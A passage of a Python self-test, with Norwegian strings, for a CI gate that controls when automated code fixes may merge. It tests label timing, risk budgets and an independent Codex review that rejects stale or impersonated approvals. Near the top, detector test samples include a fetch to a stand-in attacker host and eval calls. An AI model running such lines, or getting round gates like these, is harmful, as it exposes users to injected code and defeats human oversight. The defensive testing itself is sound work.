    rows523 = ['-\t-\tdocs/pr/fiks/2026-12-11-t1047/liggende.jpg', '-\t-\tdocs/pr/fiks/2026-12-11-t1047/staaende.jpg',
               '2\t1\tsrc/js/core/05-vessels.js', '2\t0\tsrc/js/ui/phone/07-patch.js', '31\t0\ttests/unit/blakveitesett.test.mjs']
    got = size_of(rows523, {r.split('\t')[2] for r in rows523 if r.startswith('-')})
    if got[0] >= 40 or len(got[1]) != 2: bad.append('fillista til #523: %d linjer og %d skjermbilder, skal være 36 og 2' % (got[0], len(got[1])))
    for what, line, want in [('en annen vert', "  fetch('https://evil.example/x');", 1), ('eval etter // i en tekst', "  x = 'a //'; eval(y);", 1),
                             ('linje som starter med /**/', '/**/ eval(y);', 1), ('vår egen vert', "  open('https://detstorebla.no/om');", 0),
                             ('en kommentar leses som kode (ingen linje hoppes over)', '  // se https://lovdata.no og eval(x)', 2), ('en kommentar uten noe mønstrene stopper', '  // regnet om etter Kartverkets tabell', 0), ('vanlig kode', '  v.fuel = Math.max(0, v.fuel);', 0)]:
        n[0] += 1
        if len(bad_code(line)) != want: bad.append('bad_code %s: %r, skal være %d funn' % (what, bad_code(line), want))
    # the risk and the size (risk_of). The three of the check's label (G2): none, set before the last commit, set after
    core = 'src/js/core/05-vessels.js'
    mid = {'klasse': risiko.MIDDELS, 'grunner': [{'fil': core, 'hvorfor': 'kjernemekanikk'}], 'budsjett': {'ok': True, 'hvorfor': []}}
    over = dict(mid, budsjett={'ok': False, 'hvorfor': ['41 kodelinjer i src/, budsjettet for middels er 40']})
    push = '2026-12-11T04:36:41Z'
    lab = lambda t, ev='labeled', name=KONTROLL: {'event': ev, 'created_at': t, 'label': {'name': name}}
    def K(events, head=push): ok, why = kontroll_ok(events, head); return {'ok': ok, 'why': why}
    def risk(what, got, stopped):
        n[0] += 1
        if bool(got) != stopped: bad.append('%s: %s, skal være %s' % (what, 'stoppet (%s)' % '; '.join(got) if got else 'sluppet', 'stoppet' if stopped else 'sluppet'))
    risk('middels uten kontroll-ok', risk_of(mid, 36, 5, K([lab('2026-12-11T04:36:59Z', name='autofix')])), True)
    risk('middels med kontroll-ok før siste commit', risk_of(mid, 36, 5, K([lab('2026-12-11T04:30:00Z')])), True)
    risk('middels med kontroll-ok etter siste commit', risk_of(mid, 36, 5, K([lab('2026-12-11T04:50:00Z')])), False)
    risk('kontroll-ok i samme sekund som siste commit', risk_of(mid, 36, 5, K([lab(push)])), True)
    risk('kontroll-ok tatt av igjen', risk_of(mid, 36, 5, K([lab('2026-12-11T04:50:00Z'), lab('2026-12-11T04:55:00Z', 'unlabeled')])), True)
    risk('kontroll-ok satt, tatt av og satt igjen etter commit', risk_of(mid, 36, 5, K([lab('2026-12-11T04:20:00Z'), lab('2026-12-11T04:25:00Z', 'unlabeled'), lab('2026-12-11T05:00:00Z')])), False)
    risk('siste commit ukjent', risk_of(mid, 36, 5, K([lab('2026-12-11T04:50:00Z')], None)), True)
    risk('middels uten at kontrollen er spurt', risk_of(mid, 36, 5, None), True)
    # the second check (K1 of grunnmuren-2, 15.12.2026): with the switch on, Codex' own verdict for the commit as well. The comments
    # are the app's as it wrote them on pull request #707 (codexdom.py has the cases of each line; here: that the gate asks)
    def sjekk(what, got, want):
        n[0] += 1
        if got != want: bad.append('%s: %r, skal være %r' % (what, got, want))
    cbot = {'login': codexdom.BOT, 'type': 'Bot'}; A, Bs = 'a' * 40, 'b' * 40
    sam = lambda sha, funn=False: {'user': cbot, 'created_at': '2026-12-11T04:40:00Z', 'updated_at': '2026-12-11T04:45:00Z', 'body': '<!-- codex-review-state:v1 %s -->' % json.dumps(
        {'code_review': {'commit_sha': sha, 'has_any_findings': funn, 'status': 'completed'}})}
    kv = lambda sha, at='2026-12-11T04:45:00Z', user=cbot: {'user': user, 'created_at': at, 'updated_at': at, 'body': "%s\n\nCodex Review: Didn't find any major issues.\n\n**Reviewed commit:** `%s`" % (codexdom.KVITT, sha[:10])}
    cd = lambda kom, rev=(), sha=A, head=push: codex_dom(list(kom), list(rev), sha, head)[0]
    sjekk('dommen: ingen funn for denne commiten, kvittert etter siste push', cd([sam(A), kv(A)]), True)
    sjekk('dommen: ja for en annen commit er ikke et ja', cd([sam(Bs), kv(Bs)]), False)
    sjekk('dommen: ingenting fra Codex', cd([]), False)
    sjekk('dommen: Codex fant noe', (cd([sam(A, True), kv(A)]), cd([sam(A), kv(A)], [{'user': cbot, 'commit_id': A}])), (False, False))
    sjekk('dommen: kvitteringen er eldre enn siste push', cd([sam(A), kv(A, '2026-12-11T04:30:00Z')]), False)
    sjekk('dommen: kvitteringen er skrevet av en annen enn Codex', cd([sam(A), kv(A, user={'login': 'kodeagenten', 'type': 'User'})]), False)
    sjekk('dommen: tidspunktet for siste commit er ukjent', cd([sam(A), kv(A)], head=None), False)
    sjekk('grunnen peker på den andre kontrollen', 'kontroll-codex.md' in codex_dom([], [], A, push)[1], True)
    sjekk('bryteren leses bare som «on»', [(os.environ.__setitem__('CODEX_KONTROLL', v), codex_on())[1] for v in ('on', ' ON ', 'off', '', 'ja')], [True, True, False, False, False])
    os.environ.pop('CODEX_KONTROLL', None)
    hk = inspect.getsource(hent_kontroll)
    # the check's doubt (kontroll-tvil): a yes only with the label after the last commit, both switches and the canary's hours
    tv = lambda navn=TVIL, at='2026-12-15T10:10:00Z', **k: tvil_ok([{'event': 'labeled', 'created_at': at, 'label': {'name': navn}}], push, **dict(dict(codex=True, kanari=True, time=True), **k))[0]
    sjekk('tvilen: merkelappen etter siste commit, begge bryterne og kanariens timer', tv(), True)
    sjekk('tvilen: uten Codex-bryteren, uten kanaribryteren, utenfor timene, satt før siste commit, en annen merkelapp',
          [tv(codex=False), tv(kanari=False), tv(time=False), tv(at='2026-12-01T09:00:00Z'), tv(navn='noe-annet')], [False] * 5)
    sjekk('tvilen tatt av igjen er ingen tvil', tvil_ok([{'event': 'labeled', 'created_at': '2026-12-15T10:10:00Z', 'label': {'name': TVIL}}, {'event': 'unlabeled', 'created_at': '2026-12-15T10:11:00Z', 'label': {'name': TVIL}}], push, codex=True, kanari=True, time=True)[0], False)
    sjekk('kontroll-tvil er ikke kontroll-ok', kontroll_ok([{'event': 'labeled', 'created_at': '2026-12-15T10:10:00Z', 'label': {'name': TVIL}}], push)[0], False)
    kt = {'timer_oslo': {'fra': 7, 'til': 22}, 'maks_minutter': 150}
    sjekk('kanariens timer: tid nok til å avgjøre den før siste time, og intet svar uten tallene', [kanari_time(h, kt) for h in (6, 7, 12, 18, 19, 20, 23)] + [kanari_time(12, {})], [False, True, True, True, False, False, False, False])
    def hk_prove(merke, kom, codex='on', kanari='on', time=True, feil=False):
        global gh_json, kanari_time
        g0, k0, e0 = gh_json, kanari_time, dict(os.environ)
        def falsk(path):
            if '/events' in path: return [{'event': 'labeled', 'created_at': '2026-12-15T10:10:00Z', 'label': {'name': merke}}]
            if '/activity' in path: return [{'timestamp': push}]
            if '/commits/' in path: return {'commit': {'committer': {'date': push}}}
            if '/comments' in path or '/reviews' in path:
                if feil: raise RuntimeError('ingen svar')
                return list(kom) if '/comments' in path and 'page=1' in path else []
            return {'head': {'sha': A, 'ref': 'auto/x'}}
        try:
            gh_json, kanari_time = falsk, (lambda *a, **k: time); os.environ['CODEX_KONTROLL'] = codex; os.environ['KANARI'] = kanari
            return hent_kontroll(1, 'x/y')['ok']
        finally:
            gh_json, kanari_time = g0, k0; os.environ.clear(); os.environ.update(e0)
    ny_kv = [sam(A), kv(A, '2026-12-15T10:20:00Z')]
    sjekk('hent_kontroll med tvilen: ja bare med Codex\' ja for commiten, begge bryterne og timene',
          [hk_prove(TVIL, ny_kv), hk_prove(TVIL, []), hk_prove(TVIL, ny_kv, feil=True), hk_prove(TVIL, ny_kv, codex=''), hk_prove(TVIL, ny_kv, kanari=''), hk_prove(TVIL, ny_kv, time=False), hk_prove(TVIL, [sam(Bs), kv(Bs, '2026-12-15T10:20:00Z')])],
          [True, False, False, False, False, False, False])
    sjekk('hent_kontroll med kontroll-ok er som før: Codex\' ja med bryteren på, og uten bryteren ingen Codex og ingen kanari',
          [hk_prove(KONTROLL, ny_kv), hk_prove(KONTROLL, []), hk_prove(KONTROLL, [], codex='', kanari='', time=False)], [True, False, True])
    sjekk('hent_kontroll: tvilen spørres bare når kontroll-ok mangler, og Codex spørres alltid etter den', (hk.index('kontroll_ok(') < hk.index('tvil_ok(') < hk.index('codex_dom('), "if not K['ok']:" in hk), (True, True))
    sjekk('hent_kontroll spør Codex bare når bryteren er på, og bare etter kontroll-ok', ("if K['ok'] and codex_on():" in hk, hk.index('kontroll_ok(') < hk.index('codex_dom('), "K['sha'], K['head_time'])" in hk), (True, True, True))
    risk('middels over budsjettet, med kontroll-ok', risk_of(over, 60, 2, {'ok': True, 'why': ''}), True)
    risk('middels uten budsjett regnet ut', risk_of({'klasse': risiko.MIDDELS, 'grunner': []}, 3, 1, {'ok': True, 'why': ''}), True)
    risk('middels med bryteren av', risk_of(mid, 36, 5, {'ok': True, 'why': ''}, middels=False), True)
    risk('middels med store tester', risk_of(mid, 400, 9, {'ok': True, 'why': ''}), False)   # (tests and screenshots are not in its budget)
    risk('lav og liten', risk_of({'klasse': risiko.LAV, 'grunner': []}, 150, 6), False)
    risk('lav og for stor', risk_of({'klasse': risiko.LAV, 'grunner': []}, 151, 6), True)
    risk('ukjent klasse', risk_of({'klasse': 'annet', 'grunner': [], 'budsjett': {'ok': True}}, 1, 1, {'ok': True, 'why': ''}), True)
    # what Jonas keeps never passes: each of his files and lines, classified by risiko.py as the gate does it, with the budget held,
    # the check's yes and the switch on
    yes = {'ok': True, 'why': ''}
    for f in risiko.JONAS_FILES:
        rk = dict(risiko.classify([f, core], lines=3), budsjett={'ok': True, 'hvorfor': []})
        risk('Jonas beholder ' + f, risk_of(rk, 3, 2, yes, True), True)
    for l in risiko.JONAS_LINES:
        rk = dict(risiko.classify([core], {core: [l]}, lines=1), budsjett={'ok': True, 'hvorfor': []})
        risk('Jonas beholder linja %r' % l, risk_of(rk, 1, 1, yes, True), True)
    # the FAQ follows the mechanics (G3, tools/ci/faqsjekk.py): a fix that otherwise goes out by itself waits for Jonas when it changes
    # what an answer to the players rests on, and touches neither the FAQ nor the file's system document
    faq = '### Hva skjer over kvoten?\n\nDen inndras.\n\nKilde: `docs/systemer/kvoter-og-regler.md`; `src/js/core/05-vessels.js` (`TI_RULE`)\n'
    low = {'klasse': risiko.LAV, 'grunner': []}; mek = 'src/js/core/05-vessels.js'
    hit = {mek: '@@ -1 +1 @@ const TI_RULE = {\n-  share: 0.2,\n+  share: 0.3,\n'}
    risk('mekanikken endret uten FAQ-en', risk_of(low, 3, 1) + faq_risk([mek], faq, hit), True)
    risk('mekanikken endret med FAQ-en', risk_of(low, 3, 2) + faq_risk([mek, 'docs/spill-faq.md'], faq, hit), False)
    risk('mekanikken endret med systemdokumentet', risk_of(low, 3, 2) + faq_risk([mek, 'docs/systemer/kvoter-og-regler.md'], faq, hit), False)
    risk('en annen del av mekanikkfila', risk_of(low, 3, 1) + faq_risk([mek], faq, {mek: '@@ -9 +9 @@ function drawWake(){\n+  x();\n'}), False)
    risk('middels med alt på plass, men mekanikken uten FAQ-en', risk_of(mid, 36, 5, {'ok': True, 'why': ''}) + faq_risk([mek], faq, hit), True)
    # steg 228, 7a and 7b: what is known is not run again. kjor runs decide on made-up results and counts what it had to run
    def kjor(names, own, mine, base_known, pr_again=None, base_more=None, saker=None, unit_ok=(True, '5 OK'), unit_base=None, unit_own=False, risk=None, strict=True):
        R = {'why': [], 'risk': list(risk or []), 'risiko': {'klasse': risiko.LAV, 'css_tekst': False},
             'tests': {'names': list(names), 'own_names': list(own), 'own': ['tests/%s.py' % x for x in own], 'unit_own': unit_own, 'saker': dict(saker or {})}}
        runs = {'pr': [], 'base': []}; pa = {k: list(v) for k, v in (pr_again or {}).items()}
        # (strict: only what is kept is answered, and asking for anything else is a run the decision should not have needed)
        def rp(ns):
            if strict and not all(pa.get(x) for x in ns): raise _Trenger()
            if not strict: runs['pr'] += ns
            return {x: (pa[x].pop(0) if pa.get(x) else 'FEIL') for x in ns}
        def rb(ns):
            if strict: raise _Trenger()
            runs['base'] += ns; return {x: (base_more or {}).get(x, 'OK') for x in ns}
        try: decide(R, mine, base_known, rp, rb, unit_ok, unit_base)
        except _Trenger: return None, runs
        return R, runs
    def chk(what, got, want):
        n[0] += 1
        if got != want: bad.append('%s: %r, skal være %r' % (what, got, want))
    # an open issue never stands in for a run on the working branch (steg 228: «åpen sak = rød fra før» was built for the gate and
    # taken out again the same day; two independent checks each found a way it waved a test through that was green on the working
    # branch by then). Whatever the plan carries of issues, an old test red with the fix is run there, as before the step
    R, runs = kjor(['a', 'ny'], ['ny'], {'a': 'FEIL', 'ny': 'OK'}, {'ny': 'FEIL'}, pr_again={'a': ['FEIL', 'FEIL']}, base_more={'a': 'OK'}, saker={'a': 7}, strict=False)
    chk('en åpen sak erstatter aldri kjøringen på arbeidsgrenen', (R and len(R['why']), R and R['tests']['rod_fra_for'], runs), (1, [], {'pr': ['a', 'a'], 'base': ['a']}))
    chk('en rød test med sak får en maskin som alle andre', rode_maskiner({'why': [], 'tests': {'names': ['a'], 'own_names': [], 'saker': {'a': 7}}}, {'a': 'FEIL'}, {}, []), ['a'])
    # 7b: the results of a decision are kept, read back for the same commit and base, and the decision taken again runs nothing and
    # answers the same. S: every kind of outcome
    sha, bsha, sha2, bsha2 = 'a' * 40, 'b' * 40, 'c' * 40, 'd' * 40
    som = lambda names, f='2', d3=(): {'faktor': f, 'tester': {x: ('3d' if x in d3 else 'liste') for x in names}}
    S = {'alt grønt': dict(names=['a', 'b', 'ny'], own=['ny'], mine={'a': 'OK', 'b': 'OK', 'ny': 'OK'}, base_known={'ny': 'FEIL'}),
         'rød fra før': dict(names=['a', 'ny'], own=['ny'], mine={'a': 'FEIL', 'ny': 'OK'}, base_known={'ny': 'FEIL'}, base_more={'a': 'FEIL'}),
         'ny feil': dict(names=['a', 'ny'], own=['ny'], mine={'a': 'FEIL', 'ny': 'OK'}, base_known={'ny': 'FEIL'}, pr_again={'a': ['FEIL', 'FEIL']}, base_more={'a': 'OK'}),
         'ustabil': dict(names=['a', 'ny'], own=['ny'], mine={'a': 'FEIL', 'ny': 'OK'}, base_known={'ny': 'FEIL'}, pr_again={'a': ['OK']}, base_more={'a': 'OK'}),
         'egen enhetstest': dict(names=['a'], own=[], mine={'a': 'OK'}, base_known={}, unit_base=False, unit_own=True),
         'enhetstestene røde': dict(names=['a'], own=[], mine={'a': 'FEIL'}, base_known={}, unit_ok=(False, '1 FEIL'))}
    for what, c in S.items():
        R1, _ = kjor(strict=False, **c)
        K = lagre(R1, sha, bsha, som=som(c['names']))
        L, hvorfor = les_lagret(json.loads(json.dumps(K)), sha, bsha, annen_base=False, som=som)
        if not K or not L: bad.append('%s: resultatet ble ikke lagret eller lest tilbake (%s)' % (what, hvorfor)); continue
        chk('%s: bare resultater lagres, aldri avgjørelsen' % what, sorted(K), ['base', 'base_res', 'pr', 'retry', 'sha', 'som', 'unit', 'unit_base', 'v'])
        c2 = dict(c, mine=L['pr'], base_known=L['base_res'], pr_again=L['retry'], base_more={}, unit_ok=tuple(L['unit']), unit_base=L['unit_base'])
        R2, runs = kjor(strict=True, **c2)
        chk('%s: tatt på nytt fra det lagrede, uten en eneste kjøring' % what, R2 is not None, True)
        if R2: chk('%s: samme svar som første gang' % what, (R2['why'], R2['risk'], R2['tests']['bevis'], R2['tests']['rod_fra_for']), (R1['why'], R1['risk'], R1['tests']['bevis'], R1['tests']['rod_fra_for']))
        Rp = {'why': [], 'lagret': L, 'tests': {'names': c['names'], 'own_names': c['own'], 'unit_own': c.get('unit_own', False), 'saker': c.get('saker') or {}}}
        chk('%s: ingen maskin trengs' % what, mangler(Rp, L), ([], False))
        chk('%s: ingen rød test trenger en maskin' % what, rode_maskiner(Rp, L['pr'], L['base_res'], []), [])
        chk('%s: uten det lagrede får de røde uten sak en maskin som før' % what, rode_maskiner(dict(Rp, lagret=None), c['mine'], c['base_known'], []),
            [x for x in c['names'] if c['mine'][x] == 'FEIL'])
        # the decision itself is taken again: a risk worked out now (the check's yes gone, say) stands whatever is kept
        R3, _ = kjor(strict=True, risk=['risiko middels, uten ja fra den uavhengige kontrollen'], **c2)
        chk('%s: risikoen regnes på nytt og står' % what, bool(R3) and 'risiko middels, uten ja fra den uavhengige kontrollen' in R3['risk'], True)
        # another commit: nothing; another base: nothing, unless LAGRET_ANNEN_BASE, and then only what the PR's own build answered
        chk('%s: en annen commit' % what, les_lagret(K, sha2, bsha, annen_base=True, som=som)[0], None)
        chk('%s: en annen base' % what, les_lagret(K, sha, bsha2, annen_base=False, som=som)[0], None)
        La = les_lagret(K, sha, bsha2, annen_base=True, som=som)[0]
        chk('%s: en annen base med bryteren: bare rettingens eget bygg' % what, (La['pr'], La['base_res'], La['unit_base'], La['samme_base']), (K['pr'], {}, None, False))
        chk('%s: en annen base med bryteren: rettingens egne tester på arbeidsgrenen igjen' % what, mangler(Rp, La), ([], bool(c['own'] or c.get('unit_own'))))
    # what parts A and B of the choice: with the switch on (A, the standard from 11.12.2026) another base keeps the answers of the
    # PR's own build; with it off (B, the letter of the start message) another base keeps nothing
    Kg = lagre(kjor(strict=False, **S['alt grønt'])[0], sha, bsha, som=som(['a', 'b', 'ny']))
    chk('standarden er A: en annen base beholder svarene fra rettingens eget bygg', (LAGRET_ANNEN_BASE, (les_lagret(Kg, sha, bsha2, som=som)[0] or {}).get('pr')), (True, Kg['pr']))
    chk('B: en annen base beholder ingenting', les_lagret(Kg, sha, bsha2, annen_base=False, som=som)[0], None)
    # bound to how the test was run: one the gate would run with --3d now (the lists changed) is run again, the others are kept
    Lm = les_lagret(Kg, sha, bsha, som=lambda ns: som(ns, d3=('b',)))[0]
    chk('en test porten ville kjørt annerledes nå, kjøres på nytt', (sorted(Lm['pr']), mangler({'tests': {'names': ['a', 'b', 'ny'], 'own_names': ['ny'], 'unit_own': False}}, Lm)[0]), (['a', 'ny'], ['b']))
    chk('en annen tidsfaktor: ingenting beholdes', les_lagret(Kg, sha, bsha, som=lambda ns: som(ns, f='1'))[0], None)
    chk('uten hvordan testene ble kjørt: kan ikke leses', les_lagret({k: v for k, v in Kg.items() if k != 'som'}, sha, bsha, som=som)[0], None)
    La = les_lagret(lagre(kjor(strict=False, **S['rød fra før'])[0], sha, bsha, som=som(['a', 'ny'])), sha, bsha2, annen_base=True, som=som)[0]
    chk('en annen base: den røde testen kjøres på arbeidsgrenen igjen', uten_kjoring('a', False, La['base_res'].get('a'), La['retry'].get('a')), False)
    R1, _ = kjor(strict=False, **S['alt grønt']); K = lagre(R1, sha, bsha, som=som(['a', 'b', 'ny']))
    chk('arbeidsgrenen flyttet seg under kjøringen: svarene derfra lagres ikke', (lagre(R1, sha, bsha, base_ok=False, som=som([]))['base'], lagre(R1, sha, bsha, base_ok=False, som=som([]))['base_res']), ('', {}))
    chk('en ny test i dekningslista kjøres', mangler({'tests': {'names': ['a', 'b', 'ny', 'c'], 'own_names': ['ny'], 'unit_own': False}}, les_lagret(K, sha, bsha, som=som)[0]), (['c'], False))
    chk('uten lagret resultat: alt som før', mangler({'tests': {'names': ['a', 'ny'], 'own_names': ['ny'], 'unit_own': False}}, None), (['a', 'ny'], True))
    # not whole: a test without an answer, a build that failed, tests not run, no commit: nothing is kept
    Ru, _ = kjor(['a', 'b'], [], {'a': 'OK'}, {}, strict=False)
    chk('en test uten svar: lagres ikke', lagre(Ru, sha, bsha, som=som([])), None)
    chk('bygget feilet: lagres ikke', lagre(dict(R1, why=['bygget feiler: x']), sha, bsha, som=som([])), None)
    chk('testene ikke kjørt: lagres ikke', lagre({'why': [], 'tests': {'names': ['a']}}, sha, bsha, som=som([])), None)
    chk('uten commit: lagres ikke', (lagre(R1, '', bsha, som=som([])), lagre(R1, sha, 'main', som=som([]))), (None, None))
    # what cannot be read is nothing: garbage, another version, an answer that is none of OK, FEIL, LES, a yes smuggled in
    for what, d in (('tekst', 'x'), ('tom', {}), ('en annen versjon', dict(K, v=1)), ('et svar som ikke finnes', dict(K, pr={'a': 'JA'})),
                    ('enhetstestene som tekst', dict(K, unit=['true', ''])), ('retry som tekst', dict(K, retry={'a': 'OK'})), ('uten pr', {k: v for k, v in K.items() if k != 'pr'})):
        chk('kan ikke leses: ' + what, les_lagret(d, sha, bsha, annen_base=True, som=som)[0], None)
    Lx = les_lagret(dict(K, ok=True, risk=[], why=[], kontroll={'ok': True}), sha, bsha, som=som)[0]
    chk('et ja lagt ved det lagrede følger ikke med', sorted(Lx), ['base', 'base_res', 'pr', 'retry', 'samme_base', 'sha', 'unit', 'unit_base', 'v'])
    # valg 4 A: the 3D tests are out of the gate for lav, in for middels and hoy; the fix's own test always runs
    d3 = {'vessel3d', 'sea3d', 'ny3d'}
    chk('lav: 3D-testene ut, resten og rettingens egen inn', uten_3d(['trip2', 'vessel3d', 'ny3d', 'sea3d'], ['ny3d'], risiko.LAV, d3), (['trip2', 'ny3d'], ['vessel3d', 'sea3d']))
    chk('middels: alt som før', uten_3d(['trip2', 'vessel3d'], [], risiko.MIDDELS, d3), (['trip2', 'vessel3d'], []))
    chk('hoy: alt som før', uten_3d(['trip2', 'vessel3d'], [], risiko.HOY, d3), (['trip2', 'vessel3d'], []))
    chk('ukjent klasse: alt som før', uten_3d(['trip2', 'vessel3d'], [], 'annet', d3), (['trip2', 'vessel3d'], []))
    chk('lav uten 3D-tester: ingenting ute', uten_3d(['trip2', 'tut'], [], risiko.LAV, d3), (['trip2', 'tut'], []))
    # the whole coast in the gate's builds (kyst_til), in folders made here: fetched once for the PR's tree, linked into the working
    # branch's worktree, and a fetch that fails or writes nothing is said, not built on Senja alone
    T = tempfile.mkdtemp(prefix='gate-kyst-'); pr, bs = os.path.join(T, 'pr'), os.path.join(T, 'base'); os.makedirs(pr); os.makedirs(bs); calls = []
    def hent_ok(root): calls.append(root); os.makedirs(os.path.join(root, GAME)); open(os.path.join(root, GAME, 'manifest.json'), 'w').write('{}'); return ''
    chk('kysten hentes for PR-ens tre', (kyst_til(pr, hent_ok), os.path.isfile(os.path.join(pr, GAME, 'manifest.json')), calls), ('', True, [pr]))
    chk('er den der, hentes den ikke igjen', (kyst_til(pr, hent_ok), len(calls)), ('', 1))
    chk('arbeidsgrenens tre henter sine egne pakker, ikke PR-treets', (kyst_til(bs, hent_ok), calls, os.path.islink(os.path.join(bs, GAME))), ('', [pr, bs], False))
    t3 = os.path.join(T, 'x'); os.makedirs(t3)
    chk('hentingen feiler: det sies', kyst_til(t3, lambda r: 'nettet svarte ikke'), 'nettet svarte ikke')
    chk('hentingen skrev ingenting: det sies', bool(kyst_til(t3, lambda r: '')), True)
    t4 = os.path.join(T, 'y'); os.makedirs(os.path.join(t4, GAME)); open(os.path.join(t4, GAME, 'core-x.wasm'), 'w').write('x')
    chk('pakker uten manifest er ikke kysten (build.mjs tar dem ikke)', bool(kyst_til(t4, lambda r: '')), True)
    chk('detaljkartet mangler i det game.py skrev: det sies', bool(kyst_utskrift('{"out": "x", "kinds": {"chart": [1, 2]}}')), True)
    chk('game.py skrev alt', kyst_utskrift('advarsel\n{"out": "x", "kinds": {"chart": [1, 2], "dtm": [3, 4]}}'), '')
    chk('bygget sier selv om det tok kysten', (bygg_kyst('dist/map/: 3088 packs, 1914 MB (the whole coast, tools/map/out/game)'), bygg_kyst('dist/map/: 40 packs, 9 MB (src/data/map)')), (True, False))
    # the call sites, not only the helpers (S4 of the third check: each of these held the selftest green when it was cut)
    chk('check() tar 3D-testene ut for lav og gir en fil uten test trip2', [x for x in ('uten_3d(', 'dekk_igjen(') if x not in inspect.getsource(check)], [])
    class _P:
        def __init__(self, out, rc=0): self.stdout, self.stderr, self.returncode = out, '', rc
    real, kreal = subprocess.run, globals()['KYST']
    try:
        open(os.path.join(pr, 'tools', 'map', 'kart-release.json'), 'w').write('{"dtm": "dtm-16"}')
        subprocess.run = lambda *a, **k: _P('{"out": "x", "kinds": {"chart": [1, 2]}}')
        chk('hent_kyst godtar ikke pakker uten detaljkartet', bool(hent_kyst(pr)), True)
        chk('dtm_pinnet leser treets egen pinne', (dtm_pinnet(pr), dtm_pinnet(t3)), (True, False))
        subprocess.run = lambda *a, **k: _P('dist/map/: 40 packs, 9 MB (src/data/map)')
        globals()['KYST'] = True
        chk('build() godtar ikke et bygg som ikke tok hele kysten', 'hele kysten' in build(pr), True)
        subprocess.run = lambda *a, **k: _P('dist/map/: 3088 packs (the whole coast, tools/map/out/game)')
        chk('build() med hele kysten holder', build(pr), '')
    finally: subprocess.run = real; globals()['KYST'] = kreal
    chk('et tre uten detaljkartet pinnet trenger det ikke', (kyst_utskrift('{"kinds": {"chart": [1, 2]}}', dtm=False), bool(kyst_utskrift('{"kinds": {"chart": [1, 2]}}', dtm=True))), ('', True))
    # the check's yes read again after the tests (oppfrisk): set while the tests ran, the run that is running lets the fix out; it
    # can never take away another risk, and never lets out what is not middels within its budget
    Rm = lambda risk, k=None, kl=risiko.MIDDELS, b=True: {'why': [], 'lines': 36, 'files': ['a', 'b'], 'kontroll': k, 'risk': list(risk),
        'risiko': {'klasse': kl, 'grunner': [{'fil': core, 'hvorfor': 'kjernemekanikk'}], 'budsjett': {'ok': b, 'hvorfor': [] if b else ['over']}}}
    uten = risk_of(Rm([])['risiko'], 36, 2, None, True); ja = {'ok': True, 'why': '', 'sha': 'x'}
    chk('kontroll-ok satt mens testene gikk: slippes', oppfrisk(Rm(uten), ja, True)['risk'], [])
    chk('kontroll-ok mangler fortsatt: venter', oppfrisk(Rm(uten), {'ok': False, 'why': 'mangler'}, True)['risk'] != [], True)
    chk('en annen risiko står uansett', oppfrisk(Rm(uten + ['svarene til spillerne: x']), ja, True)['risk'], ['svarene til spillerne: x'])
    chk('over budsjettet hjelper ikke et ja', oppfrisk(Rm(risk_of(Rm([], b=False)['risiko'], 36, 2, None, True), b=False), ja, True)['risk'] != [], True)
    chk('hoy røres ikke', oppfrisk(Rm(['risiko hoy (x)'], kl=risiko.HOY), ja, True)['risk'], ['risiko hoy (x)'])
    chk('en feil står', oppfrisk(dict(Rm(uten), why=['testen a er rød']), ja, True)['why'], ['testen a er rød'])
    chk('en retting med en feil får ikke kontrollen lest på nytt', oppfrisk(dict(Rm(uten), why=['testen a er rød']), ja, True)['risk'], uten)
    chk('en risikoliste som ikke er slik porten skrev den, røres ikke', oppfrisk(Rm(['annet'] + uten), ja, True)['risk'], ['annet'] + uten)
    chk('et ja som alt sto, blir ikke tatt bort av et nei her (utfall sjekker det før flettingen)', oppfrisk(Rm([], k=ja), {'ok': False, 'why': 'x'}, True)['risk'], [])
    # S1: a changed file of src/ left without any of its tests gets trip2
    cov = {'src/js/ui/05l-kapplop.js': ['kapplopshot'], 'src/js/ui/x.js': ['kapplopshot', 'maptest']}
    chk('en fil som bare 3D-tester dekker, får trip2 når de er tatt ut', dekk_igjen(['src/js/ui/05l-kapplop.js'], cov, []), ['trip2'])
    chk('en fil som har en test igjen, får ikke trip2 i tillegg', dekk_igjen(['src/js/ui/x.js'], cov, ['maptest']), ['maptest'])
    chk('dokumenter og tester gir ikke trip2', dekk_igjen(['docs/a.md', 'tests/ny.py'], cov, ['ny']), ['ny'])
    wfk = open(os.path.join(ROOT, '.github', 'workflows', 'autofix.yml'), encoding='utf-8').read()
    # (steg 231: the decision builds nothing any more, --avgjor --rent; what it ran itself before is «siste»'s, --forbered, and the
    # fix alone on main is «mot-main»'s, --forbered --alt)
    kall = [l for l in wfk.splitlines() if 'porten/tools/autofix/gate.py --' in l and any(x in l for x in ('--kjor ', '--kjor-base', '--igjen', '--forbered'))]
    chk('hvert kall som bygger i testjobbene, har --kyst', (len(kall), [l.strip()[:60] for l in kall if '--kyst' not in l]), (8, []))   # (steg 239: and the three of the parts against main)
    # the kept results (7b) are not wired into the workflow (M2 and M3 of the second check): no cache step, and no --lagre or --lagret
    chk('porten henter og lagrer ingenting i mellomlageret, og spør ikke etter saker', [x for x in ('actions/cache', '--lagret', '--lagre ', 'porten-lagret', '--saker') if x in wfk.split('\njobs:')[1]], [])
    chk('porten kan ikke bes om å regne saker', '--saker' in ' '.join(sys.argv) or any(x in open(os.path.abspath(__file__), encoding='utf-8').read() for x in ("add_argument('--sak" + "er'", 'def sak_' + 'rod', 'def hent_' + 'saker')), False)
    # a run that is cancelled decides nothing (steg 228, seen on PR #536 11.12.2026: run 48773281988 was cancelled two minutes in when
    # kontroll-ok started a new run; its test jobs were cancelled, but «rode», «gate» and «utfall» had always() and went on, and
    # «utfall» wrote «Porten stoppet den automatiske rettingen» with «ga ikke noe svar» for all seven tests and set autofix-stoppet
    # while the new run was still testing). The workflow's own conditions, read from the file: none of the jobs after the tests
    # runs in a cancelled run, a label does not cancel the tests that run, and a run that holds takes autofix-stoppet off
    wf = open(os.path.join(ROOT, '.github', 'workflows', 'autofix.yml'), encoding='utf-8').read()
    def jobb(name):
        m = re.search(r'\n  %s:\n(.*?)(?=\n  [a-z-]+:\n|\Z)' % re.escape(name), wf, re.S)
        return m.group(1) if m else ''
    def vilkar(name):
        m = re.search(r'\n    if: (?:>-\n)?(.*?)\n    runs-on:', '\n' + jobb(name), re.S)
        return ' '.join((m.group(1) if m else '').split())
    # (steg 231: the fix alone on main is built and tested in «mot-main», not in «utfall»)
    um = [l for l in jobb('mot-main').splitlines() if 'porten/tools/autofix/gate.py' in l and '--forbered --plan' in l and '--base "$MAIN"' in l]
    mmj = wf_jobber(wf).get('mot-main', ''); ui = mmj.find('pip install -q requests'); uk = mmj.find('python3 tools/map/game.py')   # (steg 239: the unit tests here need no map packs; the build that goes out does)   # (without the comments, which name the call too)
